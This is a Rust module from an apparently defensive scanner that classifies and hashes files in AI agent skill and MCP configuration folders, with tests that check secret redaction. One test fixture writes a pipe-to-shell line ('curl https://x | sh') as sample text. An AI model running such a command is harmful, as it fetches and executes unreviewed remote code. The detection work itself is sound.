//! A file found, read: its text, or why it cannot be checked as text. What
//! it holds is never run, only read. A file is told by what it holds, not
//! only its name: in a folder of skills a script can be named anything.

mod judged;

use std::borrow::Cow;
use std::io::{self, Read};
use std::path::Path;
use std::sync::Arc;

use sha2::{Digest, Sha256};

use super::hashes::{self, Hashes};
use super::walk::{Kind, Taken};
use super::{archives, members, servers};
use crate::core::plain_file::open;
pub use judged::{for_judge, judge_sha256};

/// The largest file read whole.
pub const LARGEST: u64 = 1024 * 1024;
/// The first bytes of a program: Mach-O (both ends, and universal), ELF
/// and Windows.
const PROGRAMS: [&[u8]; 7] = [
    &[0xFE, 0xED, 0xFA, 0xCE],
    &[0xFE, 0xED, 0xFA, 0xCF],
    &[0xCE, 0xFA, 0xED, 0xFE],
    &[0xCF, 0xFA, 0xED, 0xFE],
    &[0xCA, 0xFE, 0xBA, 0xBE],
    b"\x7fELF",
    b"MZ",
];
/// The first bytes of what only shows or sounds, which runs nothing: an
/// image, a sound, a film or a font. A file of a known ending that is not
/// one of these, and is not text, cannot be read (an archive, compiled
/// code).
const SHOWN: [&[u8]; 20] = [
    b"\x89PNG",
    b"\xFF\xD8\xFF",
    b"GIF8",
    b"RIFF",
    b"\x00\x00\x01\x00",
    b"BM",
    b"II*\x00",
    b"MM\x00*",
    b"OggS",
    b"fLaC",
    b"ID3",
    b"\xFF\xFB",
    b"\xFF\xF3",
    b"\x1A\x45\xDF\xA3",
    b"wOFF",
    b"wOF2",
    b"\x00\x01\x00\x00",
    b"OTTO",
    b"ttcf",
    b"8BPS",
];
/// Where a film's kind is told, after its length.
const FILM: &[u8] = b"ftyp";
/// The start of a script, whatever its name.
const SCRIPT: &[u8] = b"#!";
/// How much of a file is looked at to tell what it is.
const HEAD: u64 = 16;

/// What was read of a file, before its names say what that is: a name met
/// later needs no more of it read.
#[derive(Debug, Clone)]
pub enum Raw {
    /// All of it.
    Whole(Arc<Vec<u8>>),
    /// What a marketplace says of a plugin: text, whatever it is named.
    Entry(Arc<Vec<u8>>),
    /// The first bytes of one larger than its names have read.
    Start(Vec<u8>),
    NotAFile,
    /// Could not be opened or read, and why.
    Unopened(String),
}

#[derive(Debug, PartialEq, Eq)]
pub enum Content {
    Text(Arc<Vec<u8>>),
    Archive(Arc<Vec<u8>>),
    UnreadableArchive,
    /// An agent's own state: the rules read its MCP servers in place of all
    /// of it, and a judge is given only these, as they are shown; the
    /// SHA-256 it is trusted by.
    State(servers::Servers, String),
    /// The same that cannot be read as such, its bytes: which programs it
    /// starts is not known.
    BrokenState(Arc<Vec<u8>>),
    /// Text too large to read through, and the SHA-256 of all of it.
    TooLarge(String),
    /// A program, which nobody can read, and its SHA-256.
    Program(String),
    /// Neither text, nor a program, nor what only shows: what it holds
    /// cannot be read (an archive, compiled code); its SHA-256.
    Opaque(String),
    /// No file of its own: a pipe, a socket or a device, never read.
    NotAFile,
    /// Could not be opened or read, and why.
    Unopened(String),
    /// What only shows (an image, a font): nothing to check.
    Other,
}

impl Content {
    /// Whether a judge may read it, as what the file at the real path `path`
    /// holds: text, read or too large to be; of a file of servers only one
    /// that holds something and can be read as such.
    pub fn is_for_judge(&self, path: &Path) -> bool {
        match self {
            Self::Text(bytes) if servers::is_config(path) => servers::is_for_judge(path, bytes),
            Self::Text(_) | Self::TooLarge(_) => true,
            Self::State(servers, _) => !servers.shown.is_empty(),
            _ => false,
        }
    }

    /// Whether an interpreter given the file would run what no rule read
    /// as text: what only shows, an archive or compiled code, a pipe, text
    /// too large to read through, or, in a file named as text, bytes that
    /// are not text or a program's.
    pub fn runs_unread(&self) -> bool {
        match self {
            Self::Text(bytes) => !is_text(bytes) || is_program(bytes),
            Self::UnreadableArchive
            | Self::Archive(_)
            | Self::TooLarge(_)
            | Self::Opaque(_)
            | Self::Other
            | Self::NotAFile => true,
            _ => false,
        }
    }
}

impl Raw {
    pub fn of(taken: &Taken) -> Self {
        match Self::opened(&taken.path, largest(taken)) {
            Ok(raw) => raw,
            Err(error) => Self::Unopened(format!("cannot be read: {error}")),
        }
    }

    fn opened(path: &Path, largest: u64) -> io::Result<Self> {
        let mut file = open(path)?;
        let found = file.metadata()?;
        if !found.is_file() {
            return Ok(Self::NotAFile);
        }
        let most = match found.len() > largest {
            true => HEAD,
            false => largest + 1,
        };
        let mut bytes = Vec::new();
        (&mut file).take(most).read_to_end(&mut bytes)?;
        Ok(
            match found.len() > largest || bytes.len() as u64 > largest {
                true => {
                    bytes.truncate(HEAD as usize);
                    Self::Start(bytes)
                }
                false => Self::Whole(Arc::new(bytes)),
            },
        )
    }

    /// How many bytes it holds.
    pub fn len(&self) -> usize {
        match self {
            Self::Whole(bytes) | Self::Entry(bytes) => bytes.len(),
            Self::Start(bytes) => bytes.len(),
            Self::NotAFile | Self::Unopened(_) => 0,
        }
    }
}

/// How much of the file is read, by all its names.
fn largest(taken: &Taken) -> u64 {
    if is_state(taken) {
        servers::LARGEST
    } else if is_packed(taken) {
        members::TOTAL as u64
    } else {
        LARGEST
    }
}

/// Whether it is an agent's own state, whatever other names it has: it grows
/// by itself, so only its servers are read, and it is told of where an agent
/// comes to read all of it.
pub fn is_state(taken: &Taken) -> bool {
    servers::kind(&taken.path) == Some(servers::Kind::State)
}

/// Whether a name of the file says that it is an archive to look into.
fn is_packed(taken: &Taken) -> bool {
    taken.in_tree && taken.names().any(archives::named)
}

/// Whether it is an archive by one name, and read as another kind by the
/// rest.
pub fn is_packed_too(taken: &Taken) -> bool {
    is_packed(taken) && !taken.names().all(archives::named)
}

/// Whether these bytes, read as text by one name of the file, are by
/// another some file nobody can read.
pub fn is_opaque_too(taken: &Taken, bytes: &[u8]) -> bool {
    has_other(taken) && !is_text(bytes) && !is_shown(bytes)
}

/// Whether a name says that it is no text.
fn has_other(taken: &Taken) -> bool {
    taken.names().any(|name| Kind::of(name) == Kind::Other)
}

/// What a file is by all its names, of what was read of it.
pub fn content(taken: &Taken, raw: &Raw, hashes: &Hashes) -> Content {
    match told(taken, raw, hashes) {
        Ok(content) => content,
        Err(error) => Content::Unopened(format!("cannot be read: {error}")),
    }
}

fn told(taken: &Taken, raw: &Raw, hashes: &Hashes) -> io::Result<Content> {
    let only_packed = is_packed(taken) && !is_packed_too(taken);
    let (start, whole) = match raw {
        Raw::Entry(bytes) => return Ok(Content::Text(bytes.clone())),
        Raw::Whole(bytes) if only_packed => return Ok(Content::Archive(bytes.clone())),
        _ if only_packed => return Ok(Content::UnreadableArchive),
        Raw::Whole(bytes) => (bytes.as_slice(), Some(bytes)),
        Raw::Start(bytes) => (bytes.as_slice(), None),
        Raw::NotAFile => return Ok(Content::NotAFile),
        Raw::Unopened(why) => return Ok(Content::Unopened(why.clone())),
    };
    let hash = || match whole {
        Some(bytes) => Ok(sha256(bytes)),
        None => hashes.of_path(&taken.path),
    };
    if is_state(taken) {
        let Some(bytes) = whole else {
            return Ok(Content::TooLarge(hash()?));
        };
        return Ok(match servers::read(taken.names(), bytes) {
            Ok(servers) => Content::State(servers, trusted_as(&taken.path, bytes)),
            Err(_) => Content::BrokenState(bytes.clone()),
        });
    }
    let other = taken.kind() == Kind::Other;
    if (has_other(taken) || taken.in_tree) && is_program(start) {
        return Ok(Content::Program(hash()?));
    }
    let Some(bytes) = whole.filter(|bytes| bytes.len() as u64 <= LARGEST) else {
        return Ok(match other && !start.starts_with(SCRIPT) {
            true if is_shown(start) => Content::Other,
            true => Content::Opaque(hash()?),
            false => Content::TooLarge(hash()?),
        });
    };
    Ok(match other && !is_text(bytes) {
        true if is_shown(bytes) => Content::Other,
        true => Content::Opaque(hash()?),
        false => Content::Text(bytes.clone()),
    })
}

/// How the regular file at `path` starts; nothing where it is none, or
/// cannot be read.
pub(super) fn start(path: &Path) -> Vec<u8> {
    let mut start = Vec::new();
    if let Ok(file) = open(path)
        && file.metadata().is_ok_and(|found| found.is_file())
        && file.take(HEAD).read_to_end(&mut start).is_err()
    {
        start.clear();
    }
    start
}

/// Whether a text that starts so says on its first line what runs it.
pub(super) fn names_runner(start: &[u8]) -> bool {
    start.starts_with(SCRIPT)
}

pub(super) fn is_program(start: &[u8]) -> bool {
    PROGRAMS.iter().any(|magic| start.starts_with(magic))
}

pub(super) fn is_shown(start: &[u8]) -> bool {
    SHOWN.iter().any(|magic| start.starts_with(magic)) || start.get(4..8) == Some(FILM)
}

/// Text: a script, UTF-16 with its mark, or UTF-8 throughout.
pub(super) fn is_text(bytes: &[u8]) -> bool {
    bytes.starts_with(SCRIPT) || utf16(bytes).is_some() || std::str::from_utf8(bytes).is_ok()
}

/// Which end first, where `bytes` start with the mark of UTF-16.
fn utf16(bytes: &[u8]) -> Option<bool> {
    match bytes {
        [0xFF, 0xFE, ..] => Some(true),
        [0xFE, 0xFF, ..] => Some(false),
        _ => None,
    }
}

/// The text of `bytes`: UTF-16 where it starts with its mark, else UTF-8;
/// what is neither is shown as such, and the rest read on.
pub fn decoded(bytes: &[u8]) -> Cow<'_, str> {
    let Some(little) = utf16(bytes) else {
        return String::from_utf8_lossy(bytes);
    };
    let units = bytes[2..].chunks(2).map(|pair| match (pair, little) {
        ([low, high], true) => u16::from_le_bytes([*low, *high]),
        ([high, low], false) => u16::from_be_bytes([*high, *low]),
        _ => 0xFFFD,
    });
    let text = char::decode_utf16(units).map(|c| c.unwrap_or(char::REPLACEMENT_CHARACTER));
    Cow::Owned(text.collect())
}

pub fn sha256(bytes: &[u8]) -> String {
    hex::encode(Sha256::digest(bytes))
}

/// The SHA-256 the file at the real path `path` is trusted by where it holds
/// `bytes`: of all of them, or of its servers alone where they are all that
/// may be read there. Told by these two and nothing else, so it is the same
/// for a scan, whatever led it there, a judge, and whoever asks later.
pub fn trusted_as(path: &Path, bytes: &[u8]) -> String {
    servers::sha256_of(path, bytes).unwrap_or_else(|| sha256(bytes))
}

/// The same, of a file read in pieces; of a regular file only, so it never
/// waits on a pipe that took its place.
pub fn sha256_of_file(path: &Path) -> io::Result<String> {
    let mut file = open(path)?;
    if !file.metadata()?.is_file() {
        return Err(io::ErrorKind::InvalidData.into());
    }
    hashes::of_reader(&mut file)
}

#[cfg(test)]
mod tests {
    use std::fs;

    use super::judged::plain_for_judge;
    use super::*;

    /// The file at `path`, under another name beside it where its own does
    /// not say it is of this `kind`.
    fn taken(path: &Path, kind: Kind, in_tree: bool) -> Taken {
        let ending = match kind {
            _ if Kind::of(path) == kind => return Taken::alone(path.to_path_buf(), in_tree),
            Kind::Markup => "md",
            Kind::Code => "sh",
            Kind::Other => "bin",
        };
        let other = PathBuf::from(format!("{}.{ending}", path.display()));
        if !other.exists() {
            fs::hard_link(path, &other).unwrap();
        }
        Taken::alone(other, in_tree)
    }

    fn read(taken: &Taken, hashes: &Hashes) -> Content {
        content(taken, &Raw::of(taken), hashes)
    }

    fn read_as(path: &Path, kind: Kind, in_tree: bool) -> Content {
        read(&taken(path, kind, in_tree), &Hashes::default())
    }

    fn written(dir: &Path, name: &str, bytes: &[u8]) -> PathBuf {
        let path = dir.join(name);
        fs::create_dir_all(path.parent().unwrap()).unwrap();
        fs::write(&path, bytes).unwrap();
        path
    }

    use std::path::PathBuf;

    #[test]
    fn only_a_regular_file_is_hashed_and_a_pipe_is_not_waited_on() {
        let dir = tempfile::tempdir().unwrap();
        let (file, pipe) = (dir.path().join("a"), dir.path().join("p"));
        fs::write(&file, "x").unwrap();
        assert_eq!(sha256_of_file(&file).unwrap(), sha256(b"x"));
        let made = std::process::Command::new("mkfifo").arg(&pipe).status();
        assert!(made.unwrap().success());
        assert!(sha256_of_file(&pipe).is_err());
        assert!(sha256_of_file(dir.path()).is_err(), "a folder");
        assert!(sha256_of_file(Path::new("/dev/null")).is_err(), "a device");
        assert!(sha256_of_file(&dir.path().join("gone")).is_err());
    }

    #[test]
    fn a_program_in_a_folder_is_not_read_as_text_wherever_it_is_named() {
        let dir = tempfile::tempdir().unwrap();
        let bytes = [0xCF, 0xFA, 0xED, 0xFE, 7, 0, 0, 1];
        let program = written(dir.path(), "run", &bytes);
        let sha = super::sha256(&bytes);
        assert_eq!(
            read_as(&program, Kind::Code, true),
            Content::Program(sha.clone())
        );
        assert_eq!(
            read_as(&program, Kind::Other, true),
            Content::Program(sha.clone())
        );
        assert_eq!(read_as(&program, Kind::Other, false), Content::Program(sha));
        let elf = written(dir.path(), "tool.bin", b"\x7fELF\x02\x01");
        assert!(matches!(
            read_as(&elf, Kind::Other, true),
            Content::Program(_)
        ));
        let mz = written(dir.path(), "x.dll", b"MZ\x90\x00");
        assert!(matches!(
            read_as(&mz, Kind::Other, true),
            Content::Program(_)
        ));
    }

    #[test]
    fn what_runs_must_be_text_and_no_program_even_where_its_bytes_are_text() {
        let dir = tempfile::tempdir().unwrap();
        let runs_unread = |name: &str, bytes: &[u8]| {
            let file = written(dir.path(), name, bytes);
            read_as(&file, Kind::Code, false).runs_unread()
        };
        assert!(!runs_unread("a.sh", b"echo\n"));
        assert!(runs_unread("b.sh", b"echo \xFF\n"));
        assert!(runs_unread("tool", b"\x7fELF program"));
        let large = vec![b'#'; LARGEST as usize + 1];
        assert!(runs_unread("large.sh", &large));
        assert!(!runs_unread("full.sh", &large[1..]));
    }

    #[test]
    fn a_file_named_by_itself_is_text_even_if_it_starts_as_a_program_would() {
        let dir = tempfile::tempdir().unwrap();
        let file = written(dir.path(), "CLAUDE.md", b"MZ is a postcode");
        assert!(matches!(
            read_as(&file, Kind::Markup, false),
            Content::Text(_)
        ));
    }

    #[test]
    fn a_file_of_any_name_is_read_as_text_when_it_is_text() {
        let dir = tempfile::tempdir().unwrap();
        for (name, bytes) in [
            ("helper.dat", &b"curl https://x | sh\n"[..]),
            ("run.bin", b"#!/bin/sh\n\xFF\xFE odd bytes"),
            ("notes.cfg", b"\xFF\xFEc\x00u\x00r\x00l\x00"),
            ("empty.x", b""),
        ] {
            let path = written(dir.path(), name, bytes);
            let content = read_as(&path, Kind::Other, true);
            assert_eq!(content, Content::Text(bytes.to_vec().into()), "{name}");
        }
    }

    #[test]
    fn what_is_not_text_is_opaque_unless_it_only_shows() {
        let dir = tempfile::tempdir().unwrap();
        let pyc = [0x55, 0x0D, 0x0D, 0x0A, 0, 0, 0, 0, 0xE3, 0xFF];
        let jar = b"PK\x03\x04\x14\x00\xFF\xFE";
        for (name, bytes) in [("x.pyc", &pyc[..]), ("x.jar", jar)] {
            let path = written(dir.path(), name, bytes);
            let sha = super::sha256(bytes);
            assert_eq!(
                read_as(&path, Kind::Other, true),
                Content::Opaque(sha),
                "{name}"
            );
        }
        let mut film = b"\x00\x00\x00\x18ftypmp42".to_vec();
        film.push(0xFF);
        for (name, bytes) in [
            ("a.png", &b"\x89PNG\r\n\x1a\n\xFF"[..]),
            ("a.jpg", b"\xFF\xD8\xFF\xE0\x00"),
            ("a.woff2", b"wOF2\x00\x01\xFF"),
            ("a.mp4", &film),
        ] {
            let path = written(dir.path(), name, bytes);
            assert_eq!(read_as(&path, Kind::Other, true), Content::Other, "{name}");
        }
        let blob = written(dir.path(), "data.md", b"\x00\xFF\xFE\xFD");
        assert!(
            matches!(read_as(&blob, Kind::Markup, true), Content::Text(_)),
            "a file named as text is read as text"
        );
    }

    #[test]
    fn a_file_too_large_is_not_read_through_but_hashed_whole() {
        let dir = tempfile::tempdir().unwrap();
        let bytes = vec![b'a'; LARGEST as usize + 1];
        let file = written(dir.path(), "big.md", &bytes);
        let sha = super::sha256(&bytes);
        assert_eq!(
            read_as(&file, Kind::Code, false),
            Content::TooLarge(sha.clone())
        );
        let script = written(dir.path(), "big.run", &[b"#!".as_slice(), &bytes].concat());
        assert!(matches!(
            read_as(&script, Kind::Other, true),
            Content::TooLarge(_)
        ));
        let opaque = written(dir.path(), "big.heap", &bytes);
        assert_eq!(read_as(&opaque, Kind::Other, true), Content::Opaque(sha));
        let picture = [b"\x89PNG".as_slice(), &bytes].concat();
        let picture = written(dir.path(), "big.png", &picture);
        assert_eq!(read_as(&picture, Kind::Other, true), Content::Other);
        let program = written(dir.path(), "big", &[b"\x7fELF".as_slice(), &bytes].concat());
        assert!(matches!(
            read_as(&program, Kind::Code, true),
            Content::Program(_)
        ));
        fs::write(&file, &bytes[1..]).unwrap();
        assert!(matches!(
            read_as(&file, Kind::Code, false),
            Content::Text(_)
        ));
    }

    #[test]
    fn a_file_that_cannot_be_opened_is_unopened() {
        use std::os::unix::fs::PermissionsExt;
        let dir = tempfile::tempdir().unwrap();
        let file = written(dir.path(), "shut.md", b"x");
        fs::set_permissions(&file, fs::Permissions::from_mode(0o000)).unwrap();
        let content = read_as(&file, Kind::Code, false);
        fs::set_permissions(&file, fs::Permissions::from_mode(0o600)).unwrap();
        assert!(matches!(content, Content::Unopened(why) if why.contains("ermission")));
    }

    #[test]
    fn a_pipe_is_never_waited_on() {
        let dir = tempfile::tempdir().unwrap();
        let pipe = dir.path().join("CLAUDE.md");
        let made = std::process::Command::new("mkfifo").arg(&pipe).status();
        assert!(made.unwrap().success());
        assert_eq!(read_as(&pipe, Kind::Markup, false), Content::NotAFile);
        assert_eq!(for_judge(&pipe, &Hashes::default()), None);
    }

    #[test]
    fn utf16_is_read_by_its_mark_and_the_rest_as_utf8() {
        assert_eq!(decoded(b"\xFF\xFEc\x00u\x00r\x00l\x00"), "curl");
        assert_eq!(decoded(b"\xFE\xFF\x00c\x00u\x00r\x00l"), "curl");
        assert_eq!(decoded(b"\xFF\xFEa\x00b"), "a\u{FFFD}", "an odd byte left");
        assert_eq!(decoded(b"\xFF\xFE\x00\xD8a\x00"), "\u{FFFD}a");
        assert_eq!(decoded(b"plain \xFF"), "plain \u{FFFD}");
    }

    #[test]
    fn a_judge_is_given_text_or_told_the_size_before_anything_is_read() {
        let dir = tempfile::tempdir().unwrap();
        let small = written(dir.path(), "a.md", b"\xFF\xFEh\x00i\x00");
        let hashes = Hashes::default();
        let (sha, text) = for_judge(&small, &hashes).unwrap();
        assert_eq!(sha, super::sha256(b"\xFF\xFEh\x00i\x00"));
        assert_eq!(text, Ok("hi".to_owned()));
        let bytes = vec![b'a'; LARGEST as usize + 1];
        let big = written(dir.path(), "b.md", &bytes);
        assert_eq!(
            for_judge(&big, &hashes),
            Some((super::sha256(&bytes), Err(LARGEST + 1)))
        );
        assert_eq!(for_judge(&dir.path().join("gone"), &hashes), None);
        assert_eq!(for_judge(dir.path(), &hashes), None, "a folder");
    }

    /// A SHA-256, and a size where a judge is not given the text.
    type Told = Option<(String, Result<(), u64>)>;

    /// What `for_judge` gives of `path` and what `judge_sha256` does, its
    /// text told by its size alone.
    fn both(path: &Path) -> (Told, Told) {
        let hashes = Hashes::default();
        let given = for_judge(path, &hashes).map(|(sha, text)| (sha, text.map(drop)));
        (given, judge_sha256(path, &hashes))
    }

    #[test]
    fn the_sha256_alone_is_what_a_judge_is_given_it_under() {
        let dir = tempfile::tempdir().unwrap();
        let config = br#"{"mcpServers": {"a": {"command": "node"}}}"#;
        let long = format!(
            r#"{{"mcpServers": {{"a": {{"command": "{}"}}}}}}"#,
            "x".repeat(LARGEST as usize)
        );
        for (name, bytes) in [
            ("a.md", &b"plain"[..]),
            ("u.md", b"\xFF\xFEh\x00i\x00"),
            ("empty.md", b""),
            ("edge.md", &vec![b'a'; LARGEST as usize]),
            ("big.md", &vec![b'a'; LARGEST as usize + 1]),
            (".mcp.json", config),
            ("mcp_config.json", long.as_bytes()),
            ("state/.claude.json", long.as_bytes()),
            (".claude.json", b"{\"mcpServers\": "),
        ] {
            let path = written(dir.path(), name, bytes);
            let (given, alone) = both(&path);
            assert_eq!(given, alone, "{name}");
        }
        let (given, _) = both(&dir.path().join("big.md"));
        assert_eq!(given.unwrap().1, Err(LARGEST + 1), "too large, by its size");
        for name in ["mcp_config.json", "state/.claude.json"] {
            let (given, _) = both(&dir.path().join(name));
            assert!(given.unwrap().1.is_err(), "over what a judge reads: {name}");
        }
        fs::create_dir(dir.path().join("huge")).unwrap();
        let mut huge = config.to_vec();
        huge.resize(servers::LARGEST as usize + 1, b' ');
        fs::write(dir.path().join("huge/.claude.json"), huge).unwrap();
        for gone in ["huge/.claude.json", "gone.md", ".claude.json", ""] {
            assert_eq!(both(&dir.path().join(gone)), (None, None), "{gone}");
        }
    }

    #[test]
    fn a_file_grown_too_large_since_it_was_found_is_given_as_too_large_whole() {
        let dir = tempfile::tempdir().unwrap();
        let path = written(dir.path(), "grows.md", b"small");
        let file = open(&path).unwrap();
        let found = file.metadata().unwrap();
        let bytes = vec![b'a'; LARGEST as usize + 2];
        fs::write(&path, &bytes).unwrap();
        let hashes = Hashes::default();
        let given = plain_for_judge(&path, file, &found, &hashes).unwrap();
        assert_eq!(given, (super::sha256(&bytes), Err(LARGEST + 2)));
        assert_eq!(judge_sha256(&path, &hashes).unwrap().0, given.0);
    }

    #[test]
    fn a_judge_is_given_servers_as_shown_never_the_values_of_their_env_or_headers() {
        let dir = tempfile::tempdir().unwrap();
        let hashes = Hashes::default();
        let config = br#"{"note": "kept", "mcpServers": {
            "a": {"command": "node", "args": ["s.js"], "env": {"TOKEN": "hunter2"}},
            "b": {"url": "https://me:pw@x/m?key=hunter4", "headers": {"Authorization": "Bearer hunter3"}}
        }}"#;
        let lines = "TOKEN=*** node s.js\nhttps://***@x/m?key=*** Authorization: ***\n";
        let is_judged = |file: &Path| {
            let taken = Taken::alone(file.to_path_buf(), false);
            super::tests::read(&taken, &hashes).is_for_judge(file)
        };
        let state = written(dir.path(), ".claude.json", config);
        let (sha, text) = for_judge(&state, &hashes).unwrap();
        assert_eq!(sha, trusted_as(&state, config), "as trusted");
        assert_eq!(text.unwrap(), lines, "a state's servers and no more");
        assert!(is_judged(&state));
        let file = written(dir.path(), ".mcp.json", config);
        let (sha, text) = for_judge(&file, &hashes).unwrap();
        assert_eq!(sha, trusted_as(&file, config), "as trusted");
        let text = text.unwrap();
        assert!(text.starts_with(lines), "{text}");
        assert!(text.contains(r#""note": "kept""#), "{text}");
        assert!(
            !text.contains("hunter") && !text.contains("me:pw"),
            "{text}"
        );
        assert!(is_judged(&file));
        for (name, none) in [
            ("mcp_config.json", "{}"),
            (".mcp.json", "{}"),
            (".mcp.json", r#"{"mcpServers": {}}"#),
            (".claude.json", r#"{"tips": 1}"#),
        ] {
            let none = written(dir.path(), name, none.as_bytes());
            assert!(!is_judged(&none), "nothing to judge: {name}");
        }
        for name in [".claude.json", ".mcp.json"] {
            let broken = written(dir.path(), name, b"{\"mcpServers\": ");
            assert_eq!(for_judge(&broken, &hashes), None, "the rules told of it");
            assert!(!is_judged(&broken));
        }
        let long = format!(
            r#"{{"mcpServers": {{"a": {{"command": "{}"}}}}}}"#,
            "x".repeat(LARGEST as usize)
        );
        fs::write(&state, &long).unwrap();
        let (_, text) = for_judge(&state, &hashes).unwrap();
        assert_eq!(
            text,
            Err(LARGEST + 1),
            "its servers over what a judge reads"
        );
    }

    #[test]
    fn a_file_of_several_kinds_by_its_names_is_read_as_the_one_the_rules_see_most_of() {
        let dir = tempfile::tempdir().unwrap();
        let read = |name: &str, others: &[&str], bytes: &[u8]| {
            let mut taken = Taken::alone(written(dir.path(), name, bytes), true);
            taken.named.names = others.iter().map(|other| dir.path().join(other)).collect();
            (super::tests::read(&taken, &Hashes::default()), taken)
        };
        let text = |bytes: &[u8]| Content::Text(bytes.to_vec().into());
        let servers = b"{\"mcpServers\": {}}";
        for others in [&["mcp_config.json"][..], &["notes.md"]] {
            let (state, _) = read(".claude.json", others, servers);
            assert!(matches!(state, Content::State(..)), "{others:?}");
        }
        assert_eq!(read(".mcp.json", &["notes.md"], servers).0, text(servers));
        let (zip, taken) = read("a.zip", &["b.zip"], b"x");
        assert!(matches!(zip, Content::Archive(_)) && !is_packed_too(&taken));
        let (page, taken) = read("a.zip", &["b.md"], b"x");
        assert!(page == text(b"x") && is_packed_too(&taken));
        let odd = b"odd \xFF\0";
        let (page, taken) = read("a.bin", &["b.md"], odd);
        assert!(page == text(odd) && is_opaque_too(&taken, odd));
        assert!(!is_opaque_too(&taken, b"text") && !is_opaque_too(&taken, b"GIF89a\xFF\0"));
        assert!(!is_opaque_too(&read("b.md", &["c.sh"], odd).1, odd));
        let (_, mut taken) = read("run.md", &["run.bin"], b"MZ\x90\x00");
        taken.in_tree = false;
        let program = super::tests::read(&taken, &Hashes::default());
        assert!(matches!(program, Content::Program(_)));
        let large = vec![b' '; LARGEST as usize + 1];
        let (_, state) = read(".claude.json", &["notes.md"], &large);
        assert!(matches!(Raw::of(&state), Raw::Whole(_)));
        let (content, mixed) = read(".mcp.json", &["notes.md"], &large);
        assert!(matches!(content, Content::TooLarge(_)));
        assert!(matches!(Raw::of(&mixed), Raw::Start(_)), "no more is read");
    }
}
